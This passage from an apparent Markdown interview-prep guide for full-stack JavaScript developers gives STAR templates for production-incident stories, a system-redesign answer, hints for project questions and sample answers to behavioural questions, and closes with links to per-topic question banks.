| Performance | "During a live test with [N] students, the API slowed to [X s]…" → found DB/connection-pool/blocking code → fixed → result |
| Data bug | duplicate payments/enrolments → idempotency + unique constraint |
| Memory leak / crash | process memory kept rising → heap snapshots → unbounded cache/listener → fix |
| Integration | payment gateway webhooks failing/arriving late → retries, idempotency, reconciliation |

**Template:**
> "**Situation:** [when, impact on users]. **Task:** I was responsible for [finding and fixing it]. **Action:** first I [reproduced it / checked logs and metrics], which showed [clue]. I suspected [X], confirmed it by [Y]. As a quick fix I [mitigation], then the permanent fix was [Z]. I also added [monitoring/alert/test] so it can't silently happen again. **Result:** [metric improved, no recurrence]. **Learning:** [one line]."

### If you redesigned it today 🔄

Shows maturity. Pick 3–4 **honest** improvements:

> "I'd keep the core stack but: (1) add **TypeScript** for safer refactoring; (2) introduce **Redis caching** for hot reads like test papers and leaderboards; (3) move heavy work like question imports and result generation to a **job queue** (BullMQ); (4) use **pre-signed S3 uploads**; (5) add **automated tests + CI/CD** and structured logging/monitoring; (6) containerise with **Docker** for consistent deployments. I wouldn't jump to microservices: a well-structured modular monolith fits the team size."

### Other project questions (prepare 2–3 lines each)

| Question | Hint |
|---|---|
| What was **your individual contribution**? | modules you owned end-to-end, decisions you made |
| How did you **improve performance**? | one backend (SQL) + one frontend (bundle/re-renders) example with numbers |
| How did you **handle production bugs**? | logs → reproduce → hotfix → root cause → test → post-mortem |
| How did you **handle a database migration**? | scripts in version control, backward-compatible changes (add column → backfill → switch code → remove old), backup + tested rollback, run off-peak |
| How did you **handle large datasets**? | server-side pagination, indexes, batching, streaming exports, background jobs |
| How did you **manage API failures**? | timeouts, retries with backoff, user-friendly errors, central error handler, logging |

### Behavioural questions 🗣️

#### How do you review another developer's code?
> "I check correctness and edge cases first, then security (validation, auth), performance (N+1 queries, missing indexes, re-renders), readability, and tests. I comment on the code, not the person, explain *why*, mark nits separately from blockers, and I'm happy to pair on bigger issues. I also try to approve quickly when it's good enough, so I don't block the team."

#### How do you estimate development tasks?
> "I break the feature into small tasks (API, DB, UI, tests, deployment) and estimate each, add a buffer for unknowns and integration, and call out risks and dependencies early. If something is very uncertain, I do a short **spike** first. When I see an estimate slipping, I tell the team immediately instead of at the deadline."

#### How do you handle disagreements with team members?
> "I make sure I understand their reasoning first, then focus on data and trade-offs instead of opinions: benchmarks, a small prototype, user impact. If we still disagree, we agree on a decision-maker or timebox it, and once it's decided I commit fully. [Short real example.]"

#### Why are you looking for a change?
> "I've learned a lot at [company]: I built and owned [payments, question imports, auth] end-to-end. Now I want to work on **larger scale** and more complex systems, with stronger engineering practices like [system design, cloud, mentoring], and I see that at [their company] because [specific reason from their product/JD]."
> ⚠️ Never criticise your current employer.

#### Why should we hire you?
> "I have [4.5–5] years building full-stack products end-to-end with React, Node and SQL: not just features, but production concerns like payments, authentication, performance tuning and data imports. I'm comfortable owning a feature from database design to deployment, I communicate clearly, and I learn fast. That matches what you need for [role/JD point]."

#### More to prepare in 2–3 lines each

| Question | Angle |
|---|---|
| Tell me about yourself | present (role + stack + 1 achievement) → past (how you got here) → future (why this role). 90 seconds |
| A time you missed a deadline | own it, what you changed afterwards |
| A time you learned something quickly | a new library/tool → shipped with it |
| A time you mentored someone | code reviews, onboarding |
| Your biggest weakness | real but improving: "I used to take too much on myself; now I flag risks early and delegate" |
| Where do you see yourself in 3 years? | senior/lead, deeper in system design, mentoring |
| Do you have questions for us? | **always yes**: team structure, tech stack challenges, how success is measured in 6 months, deployment process |

### ✅ Key takeaways

- Fill in every **[bracket]** tonight with real details and numbers.
- Use STAR for stories, PADR for technical decisions. Always explain the **why** and the **trade-off**.
- Have **one** strong production-incident story and **one** performance story ready.
- Be honest: "I haven't used X in production, but here's how I'd approach it" is a good answer.

[⬆ Back to contents](#-contents)

---

# 🎯 Tricky Question Banks

Each chapter has a `questions.md` with "what does this print?" puzzles and interview questions. Predict first, then open the answer.

| Topic | Questions |
|---|---|
| closures scope | [01-closures-scope/questions.md](01-closures-scope/questions.md) |
| this call apply bind | [02-this-call-apply-bind/questions.md](02-this-call-apply-bind/questions.md) |
| prototypes | [03-prototypes/questions.md](03-prototypes/questions.md) |
| array methods | [04-array-methods/questions.md](04-array-methods/questions.md) |
| promises event loop | [06-promises-event-loop/questions.md](06-promises-event-loop/questions.md) |
| objects | [07-objects/questions.md](07-objects/questions.md) |
| tricky output | [09-tricky-output/questions.md](09-tricky-output/questions.md) |
| execution context | [10-execution-context/questions.md](10-execution-context/questions.md) |
| modern js | [11-modern-js/questions.md](11-modern-js/questions.md) |
| browser | [12-browser/questions.md](12-browser/questions.md) |
| react | [13-react/questions.md](13-react/questions.md) |
| node express | [14-node-express/questions.md](14-node-express/questions.md) |

---

🎉 **Done!** Now go back and work through the exercises folder by folder.
